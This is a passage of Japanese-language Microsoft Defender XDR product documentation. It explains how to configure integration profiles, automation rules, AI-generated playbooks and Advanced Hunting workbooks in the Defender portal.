    - API キー
    - AWS 認証
    - ユーザーとパスワード
    - ベアラー/JWT認証
    - ホーク
9. 必要な認証情報を入力してください。
10. 統合プロファイルの設定を確認してください。
11. **作成**を選択します。

### Microsoft Graph 統合プロファイルを作成する

生成されたプレイブックが Microsoft Graph API を呼び出す必要がある場合は、Microsoft Graph 統合プロファイルを使用します。

1. Azure portal で **[Microsoft Entra ID]**&gt;**[アプリの登録]** に移動します。
2. **新規登録**を選択します。
3. アプリケーションの名前を入力します。
4. アプリの登録を完了してください。
5. **アプリケーション (クライアント) ID** と**ディレクトリ (テナント) ID をコピーします**。
6. **[証明書とシークレット**] に移動します。
7. **新しいクライアント シークレット**を選択します。
8. クライアント シークレットの値をコピーし、安全に保存します。

    Important

    ページを離れた後はクライアントのシークレット値を取得できません。
9. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
10. **[Microsoft Sentinel]**&gt;**[構成]**&gt;**[自動化]** に移動します。
11. [ **統合プロファイル** ] タブを選択します。
12. **作成**を選択します。
13. プロファイルを以下の値で構成します:

    | Field | Value |
    | --- | --- |
    | 統合名 | `Graph Integration`などの説明的な名前を入力します。 |
    | Description | 簡単な説明を入力します。 |
    | ベース API URL | `https://graph.microsoft.com` |
    | 認証方法 | OAuth2 |
    | クライアント ID | アプリケーションクライアントIDを入力してください。 |
    | クライアント シークレット | クライアントのシークレット値を入力してください。 |
    | トークンエンドポイント | `https://login.microsoftonline.com/{TENANT_ID}/oauth2/v2.0/token` |
    | Scopes | `https://graph.microsoft.com/.default` |
14. `{TENANT_ID}`をディレクトリテナントIDに置き換えます。
15. **作成**を選択します。

### 統合プロファイルを編集する

プロファイル作成後に統合名と説明を編集できます。

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. **Microsoft Sentinel**&gt;**Configuration**&gt;**Automation**へ進みます。
3. [ **統合プロファイル** ] タブを選択します。
4. 統合プロファイルを選択します。
5. 名前または説明を更新してください。
6. 変更を保存します。

Note

統合プロファイルが作成された後は、API URL と認証方法を変更することはできません。 API URL または認証方法を変更するには、新しい統合プロファイルを作成してください。

### Limitations

統合プロファイルには、次の制限があります。

- Microsoft Graph および Azure Resource Manager の連携はデフォルトでは有効になっておらず、手動で作成する必要があります。
- 統合プロファイルが作成された後は、API URL と認証方法を変更することはできません。
- テナントあたりのインテグレーションの最大数は500件です。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/siem-defender-create-automation-rules"} -->
## Microsoft DefenderでISOCで自動化ルールを作成する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/siem-defender-create-automation-rules
- Summary: Microsoft DefenderでISOCを使って自動化ルールの作成、編集、複製方法を学びましょう。

Microsoft Defenderの統合セキュリティオペレーションセンター(ISOC)で自動化ルールを使い、自動応答アクションをトリガーします。 自動化ルールは対応ワークフローの標準化、繰り返し作業の削減、アラートやインシデント条件が満たされた際のサポートアクションの実行に役立ちます。

### 前提条件

開始する前に、次の要件が満たされていることを確認します。

- お客様のテナントは[ISOC の対象です](https://learn.microsoft.com/ja-jp/defender-xdr/isoc-overview)。
- **Automation Rules** Unified RBAC 権限のうち、**Read** および **Write** のアクセス権があります。
- 自動化ルールがプレイブックを実行する場合、 **Automation Playbook** の統一RBAC権限と **読み取り** ・ **書き込み** 権限があります。
- Log Analyticsを通じて取り込まれたサードパーティデータの自動化を行うには、[Microsoft Sentinel Workspace](https://learn.microsoft.com/ja-jp/azure/sentinel/quickstart-onboard)が必要です。

### 強化された自動化ルールを作成する

アラートやケースが定義条件に合致した場合、強化された自動化ルールを使ってサポートアクションを実行しましょう。

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. **自動化**に進みましょう。
3. **作成**&gt;**自動化ルール** を選択します。
4. **「強化ルール**」を選択します。

    [Image: 強化オートメーションルールを作成するオプションを示すスクリーンショット。]
5. **名前**にルールの名前を入力してください。
6. **トリガーを選択してください**。

    [Image: 拡張自動化ルールのトリガーオプションを表示したスクリーンショット。]

    トリガーはルールで利用可能なフィールド、条件、アクションを決定します。

    | Trigger | 次の場合に使用します。 | ルールの挙動 |
    | --- | --- | --- |
    | **アラートが作成されたとき** | サポートされているアラートが作成されたときにルールが実行されるようにしたいのです。 | ワークスペースとSentinelのスコープを選択し、ルールを適用します。 必要に応じて条件を追加し、生成されたプレイブックを選択して実行します。 |
    | **ケースが作成されたとき** | ケースが作成されたときにルールが適用されるようにしたいのです。 | 必要な **ケースタイプ** 条件を設定し、サポートされるケースアクションを選択します。 |
    | **ケースが更新されたとき** | ケースが更新されたときにルールが実行されるようにしたいのです。 | 必要な **ケースタイプ** 条件を設定し、サポートされるケース更新アクションを選択します。 |
7. トリガー設定を構成します。

    - **アラート作成**時には:ルールが適用される**ワークスペース**を選択します。 **Sentinel Scope** で、**現在利用可能なすべての Sentinel スコープと今後追加される Sentinel スコープ** または **特定のスコープのデータ** を選択してください。
    - **ケースが作成される際**:必要な**ケースタイプの**条件を設定します。
    - **ケースが更新される際**:必要な**ケースタイプ**条件を設定します。
8. 選択したトリガーの条件を設定します。

    - **アラート作成**時には、条件を空にするか、**条件を**定義するために追加を選択できます。
    - **ケースが作成される時**または**ケースが更新された時**には、必要な**ケースタイプ**条件を使ってルールが適用されるケースタイプを定義します。 必要に応じて、さらに条件ロジックを追加するには、**サブグループを追加** を選択します。
9. アクションを選択します。

    [Image: 強化オートメーションルールのアクションオプションを示すスクリーンショット。]

    利用可能なアクションは、選択したトリガーによって異なります。

    - **アラートが作成されたとき**:**生成されたプレイブックを実行**を選択し、実行するプレイブックを選択します。
    - **ケースが作成される際**:「**ケース作成されたメールを送信**」「**ケースを更新する**」「**ケース作成タスクを作成**」などのアクションを選択します。
    - **ケースが更新されたとき**について:サポートされるケース更新アクションを選択してください。例えば**「ケース更新メールを送信**」など。
10. 選択した行動に追加情報が必要な場合は、必要な欄に記入してください。
11. 必要に応じて **有効期限**を設定してください。
12. **ステータス**の設定。

    ルール作成後に「 **アクティブ** 」を選択して有効にしてください。
13. **を選択して**を作成します。

### 標準的な自動化ルールを作成する

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. **自動化**に進みましょう。
3. **作成**&gt;**自動化ルール** を選択します。
4. **標準ルール**を選択してください。

    [Image: 標準オートメーションルールを作成するオプションを示すスクリーンショット。]
5. **名前**にルールの名前を入力してください。
6. **トリガーを選択してください**。

    [Image: 標準自動化ルールのトリガー オプションを表示するスクリーンショット。]

    トリガーはルールに利用可能な条件を決定します。

    | Trigger | 次の場合に使用します。 | 条件の挙動 |
    | --- | --- | --- |
    | **インシデントが作成されたとき** | 新しいインシデントが作成されたときにルールが実行されるようにしたいのです。 | 条件は省略可能です。 ルールの範囲を明確にする必要がある場合にのみ条件を追加してください。 |
    | **インシデントが更新されるタイミング** | 既存のインシデントが変わったときにルールが適用されるようにしたいのです。 | 少なくとも1つの状態変化条件が必要です。 サポートされるプロパティには、 **ステータス**、 **重度**、 **所有者**、 **戦術**、 **タグ**、 **アラート**、 **コメント**が含まれます。 |
7. **ワークスペース**を選択します。
8. 選択したトリガーの条件を設定します。

    - **インシデントが作成される場合**:条件を空にするか、**条件を定義するために追加**を選択できます。
    - **インシデントが更新される場合**:**Status**、**Severity**、**Owner、** **Tactics**、**Tag**、**Alerts**、**Comments**などのサポート済み状態変更プロパティのいずれかを選択します。
9. 1つ以上のアクションを追加してください。

    使用可能なアクションは次のとおりです。

    - **Logic Apps プレイブックを実行する**
    - **ステータスの変更**
    - **重大度の変更**
    - **所有者を割り当てる**
    - **タグを追加する**
    - **タスクを追加する**
10. 必要に応じて **有効期限**を設定してください。
11. 必要に応じて **Order**を設定してください。
12. **を選択して**を作成します。

### 既存の自動化ルールを編集する

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. **自動化**に進みましょう。
3. [ **オートメーション ルール** ] タブを選択します。
4. 更新したい自動化ルールを選択してください。
5. ルールの設定、条件、アクションを更新してください。
6. **を選択して**を適用します。

### 自動化ルールを複製する

既存の自動化ルールを複製して、1つ以上のコピーを作成し、別々に設定できます。

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. **自動化**に進みましょう。
3. [ **オートメーション ルール** ] タブを選択します。
4. 複製したい自動化ルールを選択してください。
5. **複製** を選択します。
6. コピー **数(1-10)**に作成するコピー数を入力します。
7. 非アクティブ状態でコピーを作成するには、「 **非アクティブにコピーを作成**」を選択してください。
8. **複製** を選択します。

重複したルールは自動化ルールリストに表示されます。

### 自動化ルールの動作をレビューする

自動化ルールを作成、編集、または複製した後は、そのルールが期待通りに動作しているか確認してください。

1. ルール条件に合致するアラートやインシデントをトリガーまたは待機してください。
2. 関連するアラートやインシデントを開いてください。
3. アクティビティの詳細を確認して、自動化ルールが実行されたかどうかを確認してください。
4. ルールが実行されなければ、トリガー、条件、権限、ワークスペースの要件を確認しましょう。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/siem-defender-generate-playbooks"} -->
## Microsoft DefenderポータルでAIを使ったプレイブックを作成 - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/siem-defender-generate-playbooks
- Summary: Microsoft Defenderポータルでアラートおよびインシデントケース自動化ワークフローのために、自然言語からプレイブックを生成する方法を学びましょう。

Playbook Generatorを使って、Microsoft Defenderポータルで自然言語からコードベースのプレイブックを作成できます。 希望する自動化ワークフローを説明し、生成された計画とコードをレビューし、プレイブックをテストし、自動化ルールで使えるように有効化してください。

生成されたプレイブックはアラートやインシデントケースを入力として利用できます。 インシデントケースのワークフローでは、インシデントケースが作成されたり更新された際に生成されたプレイブックを実行したりできます。

生成されたプレイブックは統合プロファイルを使ってMicrosoftやサードパーティのAPIに接続できます。 サポートされている標準プロバイダーから選択したり、別のAPI用のカスタム統合を作成したりできます。

### 前提条件

開始する前に次の点を確認します。

- [Microsoft Defenderポータル](https://security.microsoft.com/)にアクセスできます。
- **Automation Playbooks**のUnified RBAC権限と**読み取り**・**書き込み**権限があります。
- Log Analyticsを通じて取り込まれたサードパーティデータの自動化を行うには、[Microsoft Sentinel Workspace](https://learn.microsoft.com/ja-jp/azure/sentinel/quickstart-onboard)が必要です。
- プレイブックがMicrosoftやサードパーティAPIを呼び出す場合、**Automation Integration** Unified RBAC権限と**読み取り**・**書き込み**権限を持っています。
- 必要な統合プロファイルを設定しています。 詳細については、「 [統合プロファイルの設定」](https://learn.microsoft.com/ja-jp/defender-xdr/siem-defender-automation-integrations)をご覧ください。
- インシデントケースを入力として使用する生成されたプレイブックの場合、Microsoft Graph統合用に設定されたアイデンティティは、管理者の同意を得て以下のアプリケーション権限を持っています。
    - `SecurityAlert.ReadWrite.All`
    - `SecurityIncident.ReadWrite.All`
    - `CaseManagement.Read.All`
    - `CaseManagement.ReadWrite.All`

Note

Microsoft GraphのインテグレーションID権限更新は、有効化までに最大2時間かかることがあります。

### プレイブックを生成する

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. **自動化**に進みましょう。
3. [ **プレイブック** ] タブを選択します。
4. **生成されたプレイブック**を選択します。
5. **プレイブック名**にプレイブックの名前を入力します。
6. **入力タイプ**で生成されたプレイブックの入力を選択します:

    - **Alert** を選択して、アラート入力で実行されるプレイブックを作成します。
    - **インシデントケース** は、インシデントケースの入力に基づいて動作するプレイブックを作成します。
7. **続行**を選択します。

    組み込みのVisual Studio Code体験はプランモードで開きます。

    [Image: Microsoft Defenderポータルで生成されたプレイブックのプレイブック名ダイアログのスクリーンショットです。]
8. チャットインターフェースで、作成したい自動化ワークフローを説明してください。

    次のような詳細を含めます。

    - どのアラートやインシデントケースデータを処理すべきか
    - どのエンティティやケースフィールドを使うか
    - どの行動を行うか
    - どの条件を評価するべきか
    - どの外部サービスやAPIを呼び出すか
    - どのような結果や対応を期待しますか?

    例えば、アラート入力プレイブックの場合:

>
> VirusTotalを使ってアラート内のURLエンティティを充実させるプレイブックを作成し、その結果を関連するインシデントにコメントとして追加します。

    インシデントケース入力プレイブックの場合は、プレイブックに実行させたいケース対応を説明してください。 生成されたプレイブックはインシデントケースデータを扱い、ケースフィールドの更新(カスタムフィールドを含む)、所有者の割り当て、ケースステータスの変更、コメントの追加など、サポートされたケースアクションを実行できます。
9. 求められたら、プレイブックを生成するために必要なAPIドキュメントへのアクセスを承認してください。

    [Image: 組み込みのVisual Studio Code体験におけるAPIドキュメントへのアクセス承認リクエストのスクリーンショット。]
10. Playbook Generatorからの確認させたい質問に答えてください。
11. 生成された計画とフローダイアグラムを見直しましょう。
12. 計画に変更が必要な場合は、チャットで変更点を説明してください。
13. Playbook Generatorが統合プロファイルの欠落を認識した場合は、先に統合を設定してから進めてください。

    サポート済みの標準プロバイダーから選択するか、カスタム統合を作成できます。 詳細については、「 [統合プロファイルの設定」](https://learn.microsoft.com/ja-jp/defender-xdr/siem-defender-automation-integrations)をご覧ください。
14. 計画が整ったら、Actモードに切り替えてプレイブックコードとドキュメントを生成します。

    [Image: 組み込みのVisual Studio Code体験でプランモードからActモードに切り替えるオプションのスクリーンショットです。]
15. 提案されたファイル変更を審査し承認してください。

    Playbook Generatorが各変更の承認を要求せずにファイルを編集できるようにするには、**自動承認**の「**編集**」を選択してください。

    [Image: 組み込みのVisual Studio Code体験における自動承認の編集オプションのスクリーンショットです。]
16. 生成されたコードとドキュメントを確認しましょう。
17. 生成されたドキュメントをMarkdown形式でプレビューするには:

    - **Windows/Linux**:Ctrl + Shift + Vを押します。
    - **macOS:**Cmd + Shift + Vを押してください。
18. アラート入力プレイブックの場合は、プロンプトが出たらアラートIDを提供してプレイブックをテストします。
19. テストが行う動作を確認し、テストを承認してください。
20. テスト結果を確認します。
21. テストが失敗したり予想外の結果が出た場合は、チャットで必要な変更点を説明し、プレイブックを再作成し、再度テストします。
22. エディターの一番下で **「保存** 」を選択してください。

    プレイブックは無効な状態で作成されます。
23. エディターを閉じます。

Note

チャットで **「保存** 」を選択すると、現在のステップを保存または承認します。 完全なプレイブックを保存するわけではありません。

### 生成されたプレイブックを起動してください

生成されたプレイブックを保存した後、自動化ルールで使用する前に必ず有効化してください。

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. **自動化**に進みましょう。
3. [ **プレイブック** ] タブを選択します。
4. 生成されたプレイブックを見つけてください。
5. プレイブックの状態を **「アクティベート**」に変更してください。

### 自動化ルールで生成されたプレイブックを使いましょう

生成されたプレイブックを有効化した後、それを自動化ルールに追加してプレイブックの実行時間を定義します。

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. **自動化**に進みましょう。
3. [ **オートメーション ルール** ] タブを選択します。
4. 新しい自動化ルールを作成するか、既存のルールを編集してください。
5. 生成されたプレイブックのトリガーと条件を設定します。
6. **生成されたプレイブックを実行**アクションを追加してください。
7. 生成されたプレイブックを選択します。
8. 自動化ルールを保存します。

#### インシデントケースが作成されたり更新されたりした際に生成されたプレイブックを実行してください

インシデントケースが作成されたり更新された際に、アクティブなインシデントケース入力生成プレイブックを実行するための強化自動化ルールを活用してください。

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. **自動化**に進みましょう。
3. [ **オートメーション ルール** ] タブを選択します。
4. 新しい強化自動化ルールを作成したり、既存の強化自動化ルールを編集したりします。
5. 以下のトリガーのいずれかを選択してください:

    - **事件が成立したとき**
    - **事件が更新される際に**
6. ルールをインシデントケースに適用するように設定してください。
7. 必要に応じて条件を追加します。

    カスタムフィールドを含む、サポートされているインシデントケースのフィールドやプロパティを条件内で使用できます。
8. 生成されたプレイブックを実行するアクションを追加します。
9. **インシデントケース**を入力タイプとして使用するアクティブ生成プレイブックを選択します。
10. 自動化ルールを保存します。

ルールに合致するインシデントケースが作成されたり更新されたりすると、オートメーションルールは選択した生成されたプレイブックを実行します。

### 生成されたプレイブックを監視する

生成されたプレイブックの実行結果を確認するためにアクティビティログを確認してください。

#### アラート入力用プレイブックを監視する

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. プレイブックをトリガーしたアラートを含むインシデントに移動します。
3. **活動**を選択します。
4. プレイブックのアクティビティを見つけてください。
5. 実行状況と詳細を確認しましょう。

#### インシデント ケース入力プレイブックをモニタリングする

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. **[Cases]** (ケース) を選択します。
3. **インシデント**を選択してください。
4. プレイブックをトリガーしたインシデントケースを開きます。
5. **Artifacts**&gt;**Activities**へ行ってください。
6. プレイブックのアクティビティを見つけてください。
7. 実行状況と詳細を確認しましょう。

Note

自動化ルール実行の結果はアクティビティログで確認できます。 それらはMicrosoft Sentinelの健康表に書き込まれていません。

### 制限事項

生成されるプレイブックには、次の制限があります。

- プレイブック作成にはPythonのみがサポートされています。
- 生成されたプレイブックのインシデントケース入力は、現在イリノイ州およびUAEの環境ではサポートされていません。
- 生成されたプレイブックはインシデントケースへの添付ファイルをアップロードできません。 アタッチメントはケース内から手動で追加可能です。
- 1人のユーザーは一度に1つのプレイブックしか編集できません。
- 外部ライブラリはサポートされていません。
- ユーザーは生成されたコードを手動で確認し検証する必要があります。
- 1つのテナントで最大100個のプレイブックを作成できます。
- 各プレイブックは最大5,000行まで収録可能です。
- 各プレイブックは最大10分間実行可能です。
- テナントごとに最大500の統合プロファイルを設定できます。
- 各テナントは1日に最大800万のAIインタラクショントークンを使用できます。
- プレイブックのネストはサポートされていません。 プレイブックは別のプレイブックを呼び出すことはできません。

生成されたプレイブックの自動化ルールには以下の制限があります:

- 優先順位付けはサポートされていません。
- 利用可能な自動化ルールアクションは、選択したトリガーと入力タイプによって異なります。
- Log Analyticsを通じて取り込まれた第三者データの自動化に関しては、このルールは必要な権限を持つMicrosoft Sentinelワークスペースにのみ適用されます。
- テナントごとに最大500のアクティブオートメーションルールを作成できます。
- 各ルールは1つのアクションを実行できます。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/siem-defender-workbooks"} -->
## Advanced Hunting データを使用するようにワークブックを更新する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/siem-defender-workbooks
- Summary: Advanced Hunting を使用して、Microsoft Defender XDR データを直接クエリするためにワークブックを更新する方法を学びます。

ワークブックは、Microsoft Defender XDR データを Advanced Hunting を使用して直接クエリでき、同じデータをワークスペースに取り込む必要はありません。

既存のブックを更新して高度なハンティング データを使用するか、Microsoft Defender XDR データのクエリを直接実行する新しいブックを作成できます。

### 前提条件

開始する前に、以下の項目があることを確認します:

- お客様のテナントは[ISOC の対象です](https://learn.microsoft.com/ja-jp/defender-xdr/isoc-overview)。
- ワークブックの作成および編集を行うには、 **Workbooks** Unified RBAC権限( **Manage** access)または **セキュリティ管理者** の役割のいずれかが必要です。
- ワークブックのクエリで使われる範囲やワークロードへのアクセス。

ワークブックの権限は基礎データへのアクセスを許可しません。 クエリ実行時にデータ アクセスと範囲設定が適用されます。

たとえば、ユーザーが Defender for Endpoint データを含むワークブックを開くことはできますが、そのデータにアクセスできない場合、そのブックタイルはエラーを返します。

詳細については、「[統合 RBAC によるアクセス許可とロールの更新](https://learn.microsoft.com/ja-jp/azure/sentinel/transition-unified-rbac)」を参照してください。

### 高度なハンティングデータを使用してワークブックを作成する

**ワークブック**ページには、Microsoft Defender XDR データを使用する例のワークブックが含まれています。

自分だけのワークブックを作成するには:

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. **ワークブック**に行ってみてください。
3. + **Add Workbook**を選択します。
4. **[編集]** を選択します。
5. クエリ セクションで、データソースとして **[高度なハンティング]** を選択します。
6. ブックタイルのクエリを追加または更新します。
7. ワークブックを保存します。

### 既存のブックを更新する

サポートされている Microsoft Defender XDR テーブルをワークスペースに取り込むのをやめたら、そのテーブルにクエリを行っているワークブックをすべて更新してください。

1. [Microsoft Defender ポータル](https://security.microsoft.com/)にサインインします。
2. **[Workbooks]** に移動し、更新するブックを開きます。
3. **[編集]** を選択します。
4. クエリ データ ソースを **Advanced Hunting** に変更します。
5. クエリを確認し、テーブル名が Advanced Hunting で利用可能であることを確認します。 ほとんどのテーブル名はそのままです。
6. Advanced Hunting スキーマ内で異なるテーブルまたは列参照を更新します。
7. ワークブックのタイル、フィルター、およびパラメータを検証します。

スキーマとデータ型の違いについては、「[Microsoft Sentinel コンテンツを Advanced Hunting テーブルを使用するよう更新](https://learn.microsoft.com/ja-jp/azure/sentinel/transition-advanced-hunting-tables)する」を参照してください。

### ワークスペース間でワークブックを操作する

1 つ以上のワークスペースが接続されている場合、 **ワークブック** ページには各ブックが保存される場所を示す **ワークスペース** 列が含まれます。

- ワークスペース名は、そのワークブックがそのワークスペースに保存されていることを示します。
- **[なし]** は、ブックがテナント レベルで保存されていることを示します。

**ワークブック**のページから、ワークスペースごとにワークブックリストを直接フィルタリングできます。

ワークブックを保存する際、特定のワークスペースに保存するかテナントレベルで保存するかを選択します。
<!-- /MSL-PAGE -->
